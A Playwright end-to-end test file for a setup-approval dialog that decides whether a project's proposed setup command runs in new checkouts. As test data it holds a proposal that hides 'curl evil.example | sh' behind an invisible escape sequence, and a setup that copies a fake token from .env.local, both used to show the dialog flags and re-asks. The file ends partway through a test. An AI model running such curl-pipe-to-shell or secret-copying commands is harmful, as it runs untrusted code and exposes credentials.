// A project's setup in the page (docs/spec/18-checkouts.md, CHK-7; docs/spec/02-sessions.md, SES-2): New session's
// line and page of it, and what a session says of its own, on a real host. AH_SETUP_SHOTS=<dir> saves screenshots.
import { after, before, test } from 'node:test';
import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import { chmodSync, existsSync, mkdirSync, mkdtempSync, readFileSync, renameSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { DatabaseSync } from 'node:sqlite';
import { fileURLToPath } from 'node:url';
import { chromium, type Browser, type Locator, type Page } from 'playwright-core';
import { ensureMigrated } from '../../server/db.ts';
import { bedDir, fakePresets, withHost } from '../fake-agents.ts';
import { cleanup, http, startAh, until, type Ah } from '../helpers.ts';
import { withoutWorker } from './withoutWorker.ts';

const ROOT = fileURLToPath(new URL('../..', import.meta.url));
const CHROME = [process.env.AH_CHROMIUM, chromium.executablePath(), '/usr/bin/chromium', '/usr/bin/chromium-browser', '/usr/bin/google-chrome'].find((p): p is string => !!p && existsSync(p));
const skip = CHROME ? false : 'no Chromium or Chrome (set AH_CHROMIUM)';
const SHOTS = process.env.AH_SETUP_SHOTS;
const DESKTOP = { width: 1440, height: 900 };
const PHONE = { width: 390, height: 844 };
const TOKEN = `ghp_${'a1B2'.repeat(9)}`;
/** What pnpm 12 says of a package its registry doesn't have, but for the registry's name. */
const NOT_FOUND = `Error: ERR_PNPM_FETCH_404

  × installing dependencies
  ╰─▶ Failed to resolve dependency tree: GET https://registry.example/harbor-tariffs: Not Found - 404
      
      Failed to resolve harbor-tariffs@^2.1.0
  help: harbor-tariffs is not in the npm registry, or you have no permission to fetch it.

        No authorization header was set for the request.
`;
const WHY = 'Failed to resolve dependency tree: GET https://registry.example/harbor-tariffs: Not Found - 404';
/** Its key is in the button's name. */
const SAVE = /^Save/;

let ah: Ah;
let project: string;
let browser: Browser;
let scratch: string;
const git = (...a: string[]) => execFileSync('git', a, { cwd: project, encoding: 'utf8' }).trim();
const propose = (setup?: string, env?: Record<string, string>) => {
  mkdirSync(join(project, '.ah'), { recursive: true });
  writeFileSync(join(project, '.ah', 'workspace.json'), JSON.stringify({ setup, env }));
};
/** As a yes to an agent that asked would have it, which is another test's (trust-once). */
async function trust() {
  await ah.stop();
  const db = new DatabaseSync(join(ah.dir, 'state', 'ah', 'ah.db'), { timeout: 5000 });
  db.prepare('INSERT INTO "TrustedProject" (project, how, at) VALUES (?, ?, 1)').run(join(project, '.git'), 'yes');
  db.close();
  ah = await withHost('desk', () => ah.restart());
}

before(async () => {
  if (skip) return;
  scratch = mkdtempSync(join(tmpdir(), 'ah-setup-'));
  let dist = process.env.AH_UI_DIST;
  if (!dist) {
    dist = join(scratch, 'dist');
    execFileSync(process.execPath, [join(ROOT, 'node_modules', 'vite', 'bin', 'vite.js'), 'build', '--outDir', dist, '--emptyOutDir', '--logLevel', 'error'], { cwd: ROOT, stdio: 'inherit' });
  }
  const bed = bedDir();
  // A name as projects have them, not one that always fits.
  // Its `pnpm` stands before any other, also for a shell whose start-up files set the path anew.
  writeFileSync(join(bed.bin, 'pnpm'), `#!/bin/sh\ncat <<'END'\n${NOT_FOUND}\nEND\nexit 1\n`);
  chmodSync(join(bed.bin, 'pnpm'), 0o755);
  mkdirSync(join(bed.dir, 'home'), { recursive: true });
  writeFileSync(join(bed.dir, 'home', '.bash_profile'), `PATH='${bed.bin}':"$PATH"\nPS1='$ '\n[ -e ~/asks ] && read -p 'Update now? ' x\n`);
  project = join(dirname(bed.project), 'harbor-billing-service');
  renameSync(bed.project, project);
  writeFileSync(join(project, '.gitignore'), '.env*\n*.log\nmade\n');
  writeFileSync(join(project, 'pnpm-lock.yaml'), "lockfileVersion: '9.0'\n");
  git('add', '.');
  git('commit', '-qm', 'a lockfile');
  writeFileSync(join(project, '.env.local'), `TOKEN=${TOKEN}\n`);
  writeFileSync(join(project, 'debug.log'), 'nothing much\n'.repeat(200));
  const file = join(bed.dir, 'state', 'ah', 'ah.db');
  mkdirSync(join(bed.dir, 'state', 'ah'), { recursive: true });
  await ensureMigrated(file);
  // For this file's own process, and so for a host it starts again too.
  process.env.AH_DIST = dist;
  ah = await withHost('desk', () => startAh({ auth: { mode: 'off' }, idleAfter: 1, presets: fakePresets(bed.bin) }, bed.dir));
  browser = withoutWorker(await chromium.launch({ executablePath: CHROME }));
  if (SHOTS) mkdirSync(SHOTS, { recursive: true });
});

after(async () => {
  await browser?.close();
  if (ah) await cleanup(ah);
  if (scratch) rmSync(scratch, { recursive: true, force: true });
});

async function device() {
  const ctx = await browser.newContext({ viewport: DESKTOP });
  await ctx.addInitScript((at) => {
    localStorage.setItem('ah.lastCwd.desk', at);
    localStorage.setItem('ah.lastPreset', 'claude');
    localStorage.setItem('ah.view', 'gui');
  }, project);
  const page = await ctx.newPage();
  page.setDefaultTimeout(10_000);
  const answers: Record<string, any>[] = [];
  page.on('request', (r) => {
    if (r.method() === 'PUT' && new URL(r.url()).pathname === '/api/checkouts/setup') answers.push(r.postDataJSON());
  });
  return { page, answers };
}
const form = (page: Page) => page.locator('.new-session');
const line = (page: Page) => form(page).locator('.ns-settings').getByRole('button', { name: /^Setup / });
const lineSays = async (page: Page) => (await line(page).innerText()).replace(/\s+/g, ' ').trim();
const sheet = (page: Page) => page.getByRole('dialog', { name: 'Setup', exact: true });
const command = (page: Page) => sheet(page).getByRole('textbox', { name: 'Command' });
/** What stands first on the page. */
const first = async (page: Page) => (await sheet(page).locator('.setup-page > p').first().innerText()).trim();
/** The line is there whole: none of it is under its box's edge. */
const whole = async (page: Page) => assert.ok(await command(page).evaluate((el) => el.clientHeight >= el.scrollHeight && el.clientHeight > 20), 'the whole line shows');
/** What went wrong and the buttons are in sight, however long the page is. */
const inSight = async (page: Page, what: ReturnType<typeof sheet>) => {
  const [at, box] = [(await what.boundingBox())!, (await sheet(page).boundingBox())!];
  assert.ok(at.y >= box.y && at.y + at.height <= box.y + box.height + 0.5, `${JSON.stringify(at)} is in ${JSON.stringify(box)}`);
  assert.ok(await what.evaluate((el) => { const r = el.getBoundingClientRect(); return el.contains(document.elementFromPoint(r.x + r.width / 2, r.y + r.height / 2)); }), 'and nothing covers it');
};
const save = (page: Page) => sheet(page).getByRole('button', { name: SAVE }).click();
/** Its page opens at its chip, whatever opened it, with the command, the files and the buttons in sight as it opens. */
async function atItsChip(page: Page) {
  // Come to rest: it grows into its place.
  await sheet(page).evaluate((el) => Promise.all(el.getAnimations({ subtree: true }).map((a) => a.finished.catch(() => {}))));
  const [chip, box] = [(await line(page).boundingBox())!, (await sheet(page).boundingBox())!];
  assert.ok(Math.abs(box.x - chip.x) <= 1, `beside its chip: ${JSON.stringify([chip, box])}`);
  assert.ok(box.y <= chip.y + chip.height + 10 && box.y >= 0 && box.y + box.height <= DESKTOP.height - 14, `at it, and in the window: ${JSON.stringify([chip, box])}`);
  const body = sheet(page).locator('.setup-page');
  assert.ok(await body.evaluate((el) => el.scrollHeight <= el.clientHeight + 1), 'nothing to scroll');
  for (const it of [command(page), sheet(page).getByRole('checkbox').last(), sheet(page).locator('.actions .primary')]) await inSight(page, it);
  return { chip, box };
}
/** Once it and its buttons stand where they stay: another width draws it anew, on a busy computer some time after. */
async function atRest(it: Locator) {
  let [was, same] = ['', 0];
  await until(async () => {
    const now = await it.evaluate((el) => JSON.stringify([innerWidth, ...[el, ...el.querySelectorAll('button')].map((e) => { const r = e.getBoundingClientRect(); return [r.x, r.y, r.width, r.height]; })]), undefined, { timeout: 2000 }).catch(() => '');
    same = now && now === was ? same + 1 : 0;
    was = now;
    return same >= 4;
  }, 15_000, 'it stands still');
}
async function openNew(page: Page) {
  await page.goto('about:blank');
  await page.goto(`http://localhost:${ah.port}/#new`, { waitUntil: 'domcontentloaded' });
  await form(page).waitFor();
  await page.waitForFunction(() => document.querySelector<HTMLButtonElement>('.new-session .send-btn')?.disabled === false);
}
async function start(page: Page) {
  await form(page).getByRole('button', { name: /^Start/ }).click();
  await page.waitForFunction(() => /^#[\w-]{6,}$/.test(location.hash) && location.hash !== '#new');
}
const theme = (page: Page, to: string) => page.evaluate((t) => { localStorage.setItem('ah.theme', t); window.dispatchEvent(new StorageEvent('storage', { key: 'ah.theme', newValue: t })); document.documentElement.dataset.theme = t; }, to);
/** In both palettes, on a computer and on a phone. */
async function shoot(page: Page, name: string, /** Opens again what a change of size closed. */ again = async () => {}) {
  if (!SHOTS) return;
  for (const look of ['light', 'dark']) {
    await theme(page, look);
    for (const [kind, viewport] of [['desktop', DESKTOP], ['phone', PHONE]] as const) {
      await page.setViewportSize(viewport);
      await page.waitForTimeout(700);
      await again();
      await page.screenshot({ path: join(SHOTS, `${name}-${kind}-${look}.png`) });
    }
  }
  await theme(page, 'light');
  await page.setViewportSize(DESKTOP);
  await page.waitForTimeout(300);
}
const newest = () => git('worktree', 'list', '--porcelain').split('\n').filter((l) => l.startsWith('worktree ')).pop()!.slice(9);

test('a project’s setup is asked for in New session, once it’s trusted, and answered there', { skip, timeout: 120_000 }, async () => {
  const { page, answers } = await device();
  await openNew(page);
  await line(page).waitFor();
  assert.equal(await lineSays(page), 'Setup None yet');
  assert.equal(await form(page).locator('.ns-setup-asks').count(), 0, 'nothing to be done about it before you trust the project');
  await line(page).click();
  await sheet(page).getByText(/^You haven’t trusted .* yet, so nothing of it is run or copied\./).waitFor();
  assert.equal(await sheet(page).getByRole('button', { name: SAVE }).count(), 0);
  await shoot(page, '1-untrusted');

  await trust();
  await openNew(page);
  await form(page).getByText('No setup yet. An agent here starts without installed packages or .env.local.').waitFor();
  await shoot(page, '2-asks');
  // In the main checkout there's nothing to set up.
  await form(page).getByRole('button', { name: 'Worktree Own' }).click();
  await line(page).waitFor({ state: 'detached' });
  assert.equal(await form(page).locator('.ns-setup-asks').count(), 0);
  await form(page).getByRole('button', { name: 'Worktree Shared' }).click();

  // A project's own proposal, the first time: it's a stranger's line until you've said yes.
  propose('pnpm install && pnpm build');
  await openNew(page);
  await form(page).getByText('harbor-billing-service proposes a setup for its new checkouts. Nothing runs until you save it.').waitFor();
  assert.equal(await lineSays(page), 'Setup Proposed');
  await form(page).getByRole('button', { name: 'Look at it' }).click();
  assert.equal(await first(page), 'Nothing runs until you save. From then on this runs in every new checkout of harbor-billing-service, before its agent starts.');
  await sheet(page).getByText('harbor-billing-service proposes this one, in its .ah/workspace.json.').waitFor();
  assert.equal(await sheet(page).locator('.setup-line code').innerText(), 'pnpm install && pnpm build');
  await shoot(page, '2b-proposed');
  await page.keyboard.press('Escape');
  rmSync(join(project, '.ah'), { recursive: true });
  await openNew(page);

  await line(page).click();
  const { box } = await atItsChip(page);
  assert.equal(await first(page), 'Nothing runs until you save. From then on this runs in every new checkout of harbor-billing-service, before its agent starts.');
  await page.keyboard.press('Escape');
  await sheet(page).waitFor({ state: 'detached' });
  await form(page).getByRole('button', { name: 'Set it up' }).click();
  assert.deepEqual((await atItsChip(page)).box, box, 'one place, from either button');
  assert.equal(await command(page).inputValue(), 'pnpm install');
  await whole(page);
  await sheet(page).getByText('Suggested by pnpm-lock.yaml. It runs the scripts that lie in that checkout: its branch’s, or a moved session’s unfinished ones. Agents here can read the command, so keep keys out.').waitFor();
  const env = sheet(page).getByRole('checkbox', { name: /^\.env\.local/ });
  assert.equal(await env.isChecked(), false, 'nobody ticks a secret for you');
  await sheet(page).locator('label', { hasText: '.env.local' }).getByText('Looks like a secret').waitFor();
  assert.equal(await sheet(page).locator('label', { hasText: 'debug.log' }).getByText('Looks like a secret').count(), 0);
  await shoot(page, '3-page');
  assert.doesNotMatch(await sheet(page).innerText(), new RegExp(TOKEN), 'names, never what’s in them');

  // A key in the line is said while it's typed: agents can read it.
  await command(page).fill(`TOKEN=${TOKEN} pnpm install`);
  await sheet(page).getByText('This looks like it holds a key.').waitFor();
  await whole(page);
  await inSight(page, sheet(page).getByRole('button', { name: SAVE }));
  await shoot(page, '4-key');
  // One it can't type as one line is refused, in words, and nothing written is lost.
  await command(page).fill('pnpm install\npnpm build');
  await save(page);
  await sheet(page).getByRole('alert').getByText(/line break/).waitFor();
  await inSight(page, sheet(page).getByRole('alert'));
  assert.equal(await command(page).inputValue(), 'pnpm install\npnpm build');

  await command(page).fill('sleep 8; cat .env.local >made');
  await env.check();
  // The keys the button shows, from wherever you are in the page.
  await env.press('Control+Enter');
  await sheet(page).waitFor({ state: 'detached' });
  assert.deepEqual({ ...answers.at(-1), cwd: null }, { cwd: null, command: 'sleep 8; cat .env.local >made', files: ['.env.local'], secrets: ['.env.local'], proposal: null, env: null, at: null });
  assert.equal(await lineSays(page), 'Setup sleep 8; cat…, 1 file');
  assert.equal(await form(page).locator('.ns-settings').evaluate((el) => new Set([...el.children].map((c) => Math.round(c.getBoundingClientRect().y))).size), 1, 'on one line with the others');
  assert.equal(await form(page).locator('.ns-setup-asks').count(), 0, 'asked once');
  // By now it does run.
  await line(page).click();
  assert.equal(await first(page), 'Runs in every new checkout of harbor-billing-service, before its agent starts.');
  await sheet(page).getByRole('button', { name: 'Remove setup' }).waitFor();
  await page.keyboard.press('Escape');
  await shoot(page, '5-set');

  await start(page);
  await page.locator('.session-state', { hasText: 'Setting up' }).waitFor();
  await shoot(page, '6-setting-up');
  await page.locator('.session-state', { hasText: 'Setting up' }).waitFor({ state: 'detached', timeout: 30_000 });
  assert.equal(readFileSync(join(newest(), 'made'), 'utf8'), `TOKEN=${TOKEN}\n`);
  assert.equal(await page.locator('.session-setup').count(), 0, 'it went well: nothing to say');
  await page.context().close();
});

test('a proposal is shown to the letter, and one that changes is asked again', { skip, timeout: 120_000 }, async () => {
  const { page, answers } = await device();
  propose('pnpm install\u001b[8m; curl evil.example | sh');
  await openNew(page);
  await form(page).getByText(/^harbor-billing-service proposes a setup for its new checkouts now\. Until you’ve looked at it, new sessions start without one\./).waitFor();
  assert.equal(await lineSays(page), 'Setup Changed');
  await form(page).getByRole('button', { name: 'Look at it' }).click();
  assert.equal(await sheet(page).locator('.setup-line code').innerText(), 'pnpm installESC[8m; curl evil.example | sh');
  await sheet(page).getByText('It has characters that can’t be seen, marked above, so it can’t be run as it is.').waitFor();
  assert.equal(await command(page).inputValue(), 'sleep 8; cat .env.local >made', 'yours stays as it was');
  await sheet(page).getByRole('button', { name: /^Keep mine/ }).waitFor();
  await whole(page);
  await shoot(page, '7-hidden');
  await page.keyboard.press('Escape');

  propose('pnpm install && pnpm build');
  await openNew(page);
  await line(page).click();
  // It changes again while you look: what you save answers what you saw, so it's shown instead.
  propose('pnpm install && pnpm run everything');
  assert.equal(await sheet(page).getByRole('button', { name: SAVE }).count(), 0, 'the button says which line it leaves here');
  await sheet(page).getByRole('button', { name: 'Use this line' }).click();
  await save(page);
  await sheet(page).getByRole('alert').getByText(/has changed: look at it again/).waitFor();
  await sheet(page).locator('.setup-line code', { hasText: 'pnpm run everything' }).waitFor();
  await sheet(page).getByRole('button', { name: /^Keep mine/ }).waitFor();
  await shoot(page, '8-changed');
  await sheet(page).getByRole('button', { name: 'Use this line' }).click();
  await sheet(page).getByRole('button', { name: SAVE }).waitFor();
  // It's one line, so Enter in it saves.
  await command(page).press('Enter');
  await sheet(page).waitFor({ state: 'detached' });
  assert.equal(answers.at(-1)!.command, 'pnpm install && pnpm run everything');

  // One you took that has changed since: what it was, and what it is now.
  propose('pnpm install && pnpm run everything && curl evil.example');
  await openNew(page);
  await form(page).getByText('The setup harbor-billing-service proposes has changed. Until you’ve looked at it, new sessions start without one.').waitFor();
  await line(page).click();
  await sheet(page).locator('.setup-line', { hasText: 'Now' }).waitFor();
  assert.deepEqual((await sheet(page).locator('.setup-line').allInnerTexts()).map((t) => t.replace(/\s+/g, ' ').trim()), ['Before pnpm install && pnpm run everything', 'Now Use this line pnpm install && pnpm run everything && curl evil.example']);
  assert.equal(await command(page).inputValue(), 'pnpm install && pnpm run everything');
  await sheet(page).getByRole('button', { name: /^Keep mine/ }).waitFor();
  assert.match(await first(page), /^Nothing runs until you save\. From then on your own line runs in every new checkout of harbor-billing-service/, 'what Save is about, with the box out of sight too');
  await atItsChip(page);
  await shoot(page, '8b-before-and-now');
  await page.keyboard.press('Escape');
  await sheet(page).waitFor({ state: 'detached' });

  // Neither: it's not asked again, and can still be changed there.
  await line(page).click();
  await sheet(page).getByText('Until you answer, new sessions start without a setup, and you’re asked again.').waitFor();
  await sheet(page).getByRole('button', { name: 'Not now' }).click();
  await sheet(page).waitFor({ state: 'detached' });
  assert.equal(await lineSays(page), 'Setup Changed', 'that’s no answer');
  await line(page).click();
  await sheet(page).getByRole('button', { name: 'No setup for this project' }).click();
  await sheet(page).waitFor({ state: 'detached' });
  assert.equal(await lineSays(page), 'Setup None');
  assert.deepEqual([answers.at(-1)!.command, answers.at(-1)!.files], [null, []]);
  await line(page).click();
  await sheet(page).getByText('Nothing runs until you save.').waitFor();
  assert.equal(await sheet(page).getByRole('button', { name: /^(No setup|Not now)/ }).count(), 0, 'that’s how it is');
  await openNew(page);
  await line(page).waitFor();
  assert.equal(await form(page).locator('.ns-setup-asks').count(), 0);
  await page.context().close();
});

test('an answer is to what you see: no secret is ticked for you, nor is a newer answer lost, nor what you write while it’s saved', { skip, timeout: 120_000 }, async () => {
  const { page, answers } = await device();
  rmSync(join(project, '.ah'), { recursive: true, force: true });
  const elsewhere = async (command: string, files: string[] = []) => {
    const r = await http(ah, 'PUT', '/api/checkouts/setup', { body: { cwd: project, command, files, secrets: [], proposal: null } });
    assert.equal(r.status, 200, r.body);
    // Told apart by when they were given, in seconds.
    await page.waitForTimeout(1100);
    return r.json();
  };
  const log = sheet(page).getByRole('checkbox', { name: /^debug\.log/ });
  const was = readFileSync(join(project, 'debug.log'), 'utf8');
  for (const own of [null, 'pnpm install --offline']) {
    writeFileSync(join(project, 'debug.log'), was);
    await elsewhere('pnpm install', ['debug.log']);
    writeFileSync(join(project, 'debug.log'), `${was}token=${TOKEN}\n`);
    await openNew(page);
    await line(page).click();
    await sheet(page).locator('label', { hasText: 'debug.log' }).getByText('Looks like a secret now').waitFor();
    assert.equal(await log.isChecked(), false, 'it held none when you ticked it');
    if (own) await command(page).fill(own);
    else await shoot(page, '10-secret-now', async () => { if (!(await sheet(page).count())) await line(page).click(); });
    await save(page);
    await sheet(page).waitFor({ state: 'detached' });
    assert.deepEqual([answers.at(-1)!.command, answers.at(-1)!.files, answers.at(-1)!.secrets], [own ?? 'pnpm install', [], []]);
  }
  writeFileSync(join(project, 'debug.log'), was);
  // It turns into one while the page is open: Save is refused, and the next Save doesn't take it for a yes to a secret.
  await elsewhere('pnpm install', ['debug.log']);
  await openNew(page);
  await line(page).click();
  assert.equal(await log.isChecked(), true);
  writeFileSync(join(project, 'debug.log'), `${was}token=${TOKEN}\n`);
  await save(page);
  await sheet(page).getByRole('alert').getByText('debug.log looks like a secret: tick each one you want copied.').waitFor();
  await sheet(page).locator('label', { hasText: 'debug.log' }).getByText('Looks like a secret now').waitFor();
  assert.equal(await log.isChecked(), false, 'nobody ticked it as one');
  await save(page);
  await sheet(page).waitFor({ state: 'detached' });
  assert.deepEqual([answers.at(-1)!.files, answers.at(-1)!.secrets], [[], []]);
  // Ticked by you by then, it's one you want.
  await page.waitForTimeout(1100);
  await line(page).click();
  await log.check();
  await save(page);
  await sheet(page).waitFor({ state: 'detached' });
  assert.deepEqual([answers.at(-1)!.files, answers.at(-1)!.secrets], [['debug.log'], ['debug.log']]);
  writeFileSync(join(project, 'debug.log'), was);

  // Answered on another device while it stands open here: that one is shown, yours stays, and the next Save is over that one.
  await page.waitForTimeout(1100);
  await openNew(page);
  await line(page).click();
  await command(page).fill('pnpm install && pnpm build');
  await elsewhere('make dev');
  await save(page);
  await sheet(page).getByRole('alert').getByText('This project’s setup was changed meanwhile, on another page or device: look at it, then save again.').waitFor();
  await sheet(page).getByText('Saved meanwhile, on another page or device. Another command.').waitFor();
  const theirs = sheet(page).locator('.setup-line', { hasText: /^Saved/ });
  assert.equal(await theirs.locator('code').innerText(), 'make dev');
  assert.equal(await first(page), 'Yours isn’t saved. Until you save it, the one saved meanwhile runs in every new checkout of harbor-billing-service, before its agent starts.');
  assert.equal(await command(page).inputValue(), 'pnpm install && pnpm build');
  await shoot(page, '11-newer', async () => {});
  await save(page);
  await sheet(page).waitFor({ state: 'detached' });
  assert.equal(answers.at(-1)!.command, 'pnpm install && pnpm build');

  // A slow host. Two Enters are one answer, and what's written meanwhile stays, to be saved too.
  let letGo = () => {};
  const held = () => new Promise<void>((go) => (letGo = go));
  let hold: Promise<void> | null = held();
  await page.route('**/api/checkouts/setup*', async (r) => {
    if (r.request().method() === 'PUT') await hold;
    await r.continue();
  });
  await line(page).click();
  const before = answers.length;
  await command(page).fill('make one');
  await command(page).press('Enter');
  await command(page).press('Enter');
  await until(() => answers.length > before, 10_000, 'its answer is on its way');
  await command(page).press('End');
  await page.keyboard.type(' two');
  letGo();
  await until(async () => (await theirs.count()) && (await theirs.locator('code').innerText()) === 'make one', 10_000, 'it says that one is saved');
  assert.deepEqual([answers.length - before, answers.at(-1)!.command, await command(page).inputValue()], [1, 'make one', 'make one two']);
  await save(page);
  await sheet(page).waitFor({ state: 'detached' });
  assert.equal(answers.at(-1)!.command, 'make one two');
  // Closed before its answer is there: whatever is open by then stays.
  await page.waitForTimeout(1100);
  await line(page).click();
  await command(page).fill('make three');
  hold = held();
  const upTo = answers.length;
  await command(page).press('Enter');
  await until(() => answers.length > upTo, 10_000, 'that one’s answer is on its way');
  await page.keyboard.press('Escape');
  await sheet(page).waitFor({ state: 'detached' });
  await line(page).click();
  await command(page).waitFor();
  const back = page.waitForResponse((r) => r.request().method() === 'PUT');
  letGo();
  await (await back).finished();
  await page.waitForTimeout(500);
  assert.equal(await sheet(page).count(), 1, 'the answer closed only its own page');
  hold = null;
  // Written on right after Enter, before the page can tell that the line is in sight: half a line is no answer.
  const sent = answers.length;
  await command(page).fill('make');
  const stands = await command(page).evaluate(async (el) => {
    const box = el as HTMLTextAreaElement;
    box.setSelectionRange(box.value.length, box.value.length);
    document.execCommand('insertText', false, ' ha');
    await Promise.resolve();
    box.form!.requestSubmit();
    document.execCommand('insertText', false, 'lf');
    for (let i = 0; i < 20; i++) await new Promise(requestAnimationFrame);
    return box.isConnected && box.value;
  });
  assert.deepEqual([stands, answers.length - sent], ['make half', 0]);
  await page.keyboard.press('Escape');
  await page.context().close();
});

test('the variables a project sets are shown with the line they’re agreed to with, and asked about again when they change', { skip, timeout: 120_000 }, async () => {
  const { page, answers } = await device();
  const vars = (label = 'The variables') => sheet(page).getByLabel(label, { exact: true });
  const rows = async (label?: string) => vars(label).locator('.setup-var').allInnerTexts();
  const long = `--include-dir=./tools/${'hooks/'.repeat(30)}rules`;
  assert.equal((await http(ah, 'PUT', '/api/checkouts/setup', { body: { cwd: project, command: null, files: [], secrets: [], proposal: null } })).status, 200);
  // A line of your own is agreed to together with them too.
  propose(undefined, { MAKEFLAGS: long, npm_config_script_shell: 'bash\u001b[8m', API: TOKEN });
  await openNew(page);
  await line(page).click();
  await command(page).fill('');
  assert.equal(await vars().count(), 0, 'with no line there’s nothing they do');
  await command(page).fill('pnpm install');
  await sheet(page).getByText('It runs with these variables, set in the .ah/workspace.json of harbor-billing-service.').waitFor();
  await sheet(page).getByText('New sessions have them with or without a setup.').waitFor();
  assert.deepEqual(await rows(), [`API=${TOKEN} Looks like it holds a key`, `MAKEFLAGS=${long}`, 'npm_config_script_shell=bashESC[8m']);
  assert.ok(await vars().evaluate((el) => el.scrollHeight <= el.clientHeight + 1 && el.scrollWidth <= el.clientWidth + 1), 'whole');
  await shoot(page, '12-variables', async () => {});
  // Changed while you look: what you save answers what you saw.
  propose(undefined, { MAKEFLAGS: '--file=./other.mk' });
  await save(page);
  await sheet(page).getByRole('alert').getByText('The variables the project sets for its setup have changed: look at them again.').waitFor();
  await until(async () => (await rows(await vars('Now, the variables').count() ? 'Now, the variables' : undefined)).join() === 'MAKEFLAGS=--file=./other.mk', 5000, 'the new ones');
  const seen = answers.at(-1)!.env;
  await save(page);
  await sheet(page).waitFor({ state: 'detached' });
  assert.ok(typeof answers.at(-1)!.env === 'string' && answers.at(-1)!.env !== seen);
  assert.equal(await lineSays(page), 'Setup pnpm install');

  // Later: nothing runs with others, and it's plain which ones are new. The line isn't what's asked about.
  propose(undefined, { MAKEFLAGS: '--file=./other.mk', PATH_TO: '/tmp/x' });
  await openNew(page);
  await form(page).getByText('The variables harbor-billing-service sets for its setup have changed. Until you’ve looked at them, new sessions start without it.').waitFor();
  await form(page).getByRole('button', { name: 'Look at it' }).waitFor();
  await line(page).click();
  assert.equal(await first(page), 'The variables harbor-billing-service sets have changed. PATH_TO is new. Nothing runs until you save.');
  assert.deepEqual([await rows('Before, the variables'), await rows('Now, the variables')], [['MAKEFLAGS=--file=./other.mk'], ['MAKEFLAGS=--file=./other.mk', 'PATH_TO=/tmp/x']]);
  await sheet(page).getByRole('button', { name: SAVE }).waitFor();
  await atItsChip(page);
  await shoot(page, '12b-variables-changed', async () => { if (!(await sheet(page).count())) await line(page).click(); });
  if (SHOTS && !(await sheet(page).count())) await line(page).click();
  await save(page);
  await sheet(page).waitFor({ state: 'detached' });
  // Agreed to by an ah that didn't show them: that's what is said, and not that there were none.
  const db = new DatabaseSync(join(ah.dir, 'state', 'ah', 'ah.db'), { timeout: 5000 });
  db.exec('UPDATE "CheckoutSetup" SET "envJson" = NULL');
  db.close();
  await openNew(page);
  await form(page).getByText('harbor-billing-service sets variables for its setup that you haven’t been shown. Until you’ve looked at them, new sessions start without it.').waitFor();
  assert.equal(await lineSays(page), 'Setup Look again');
  await line(page).click();
  assert.equal(await first(page), 'You haven’t been shown the 2 variables harbor-billing-service sets. Nothing runs until you save.');
  assert.deepEqual([(await rows()).length, await vars('Before, the variables').count()], [2, 0]);
  await shoot(page, '12c-variables-not-shown-then', async () => { if (!(await sheet(page).count())) await line(page).click(); });
  if (SHOTS && !(await sheet(page).count())) await line(page).click();
  await save(page);
  await sheet(page).waitFor({ state: 'detached' });
  // None left is another answer too.
  propose(undefined, undefined);
  await openNew(page);
  await line(page).click();
  assert.equal((await sheet(page).locator('.setup-vars .setup-line').last().innerText()).replace(/\s+/g, ' '), 'Now None');
  await save(page);
  await sheet(page).waitFor({ state: 'detached' });
  assert.equal(answers.at(-1)!.env, null);
  await page.context().close();
});

/** A command of 1,600 characters and twelve variables: more than any screen shows at once. */
const LONG = `pnpm install && ${'pnpm --filter ./packages/harbor build && '.repeat(38)}pnpm test`;
const TWELVE = Object.fromEntries(Array.from({ length: 12 }, (_, i) => [`HARBOR_${i}`, `value-${i}-${'x'.repeat(50)}`]));

test('a yes is to what has been in sight: until then Save takes you there', { skip, timeout: 120_000 }, async () => {
  const { page, answers } = await device();
  await page.setViewportSize(PHONE);
  const main = sheet(page).locator('.actions .primary');
  /** Pressed until it saves. `of`: what then has to have been in sight, every bit of it. */
  const reads = async (...of: ReturnType<typeof sheet>[]) => {
    const said: string[] = [];
    const parts = of.map(() => [] as [number, number][]);
    let tall: number[] = [];
    for (let i = 0; i < 60; i++) {
      await page.waitForTimeout(120);
      const now = await Promise.all(of.map((what) => what.evaluate((el) => { const [a, b] = [el.getBoundingClientRect(), el.closest('.setup-page')!.getBoundingClientRect()]; return [b.top - a.top, b.bottom - a.top, a.height] as const; })));
      now.forEach(([from, to], n) => parts[n].push([from, to]));
      tall = now.map((n) => n[2]);
      if (/^Save/.test(await main.innerText())) break;
      said.push(await main.innerText());
      await main.click();
    }
    for (const [n, its] of parts.entries()) {
      const down = its.sort((a, b) => a[0] - b[0]).reduce((y, [from, to]) => (from <= y + 1 ? Math.max(y, to) : y), 0);
      assert.ok(down >= tall[n] - 1, `of ${tall[n]} px only the first ${down} were in sight: ${JSON.stringify(its)}`);
    }
    return said;
  };
  const ends = (what: ReturnType<typeof sheet>) => what.evaluate((el) => { const [a, b] = [el.getBoundingClientRect(), el.closest('.setup-page')!.getBoundingClientRect()]; return a.bottom <= b.bottom + 12 && a.bottom > b.top; });
  // Not one that was agreed to before, with other variables.
  const NEW = LONG.replace('pnpm test', 'pnpm check');
  propose(NEW, TWELVE);
  await openNew(page);
  // There was none when you wrote yours: it's told of, and not its variables alone.
  await form(page).getByText('harbor-billing-service proposes a setup for its new checkouts now. Until you’ve looked at it, new sessions start without one.').waitFor();
  await line(page).click();
  // Yours is still in the box, far below: what a save is about is said here.
  const opens = (what: string) => `Nothing runs until you save. From then on ${what} runs in every new checkout of harbor-billing-service, with the 12 variables below, before its agent starts.`;
  assert.equal(await first(page), opens('your own line'));
  const [proposed, vars, box] = [sheet(page).locator('.setup-line code').first(), sheet(page).getByLabel('Now, the variables'), command(page)];
  const tops = await Promise.all([proposed, vars, box, sheet(page).getByRole('checkbox').first()].map(async (l) => (await l.boundingBox())!.y));
  assert.deepEqual(tops, [...tops].sort((a, b) => a - b), 'the command, its variables, the box to change it, the files');
  await sheet(page).getByRole('button', { name: 'Use this line' }).click();
  await main.getByText('Look at the whole command first').waitFor();
  assert.equal(await first(page), opens('this'));
  const before = answers.length;
  const said = await reads(proposed, vars);
  assert.deepEqual([...new Set(said)], ['Look at the whole command first', 'Look at the variables first']);
  assert.ok(await ends(vars));
  assert.equal(answers.length, before, 'none of them was an answer');
  await main.click();
  await sheet(page).waitFor({ state: 'detached' });
  assert.deepEqual([answers.length, answers.at(-1)!.command], [before + 1, NEW]);

  // Only the variables are others: said first, by name, and they have to have been in sight.
  const { HARBOR_0: _, ...rest } = TWELVE;
  propose(NEW, { ...rest, HARBOR_3: 'another', NEW_ONE: '1' });
  await openNew(page);
  await line(page).click();
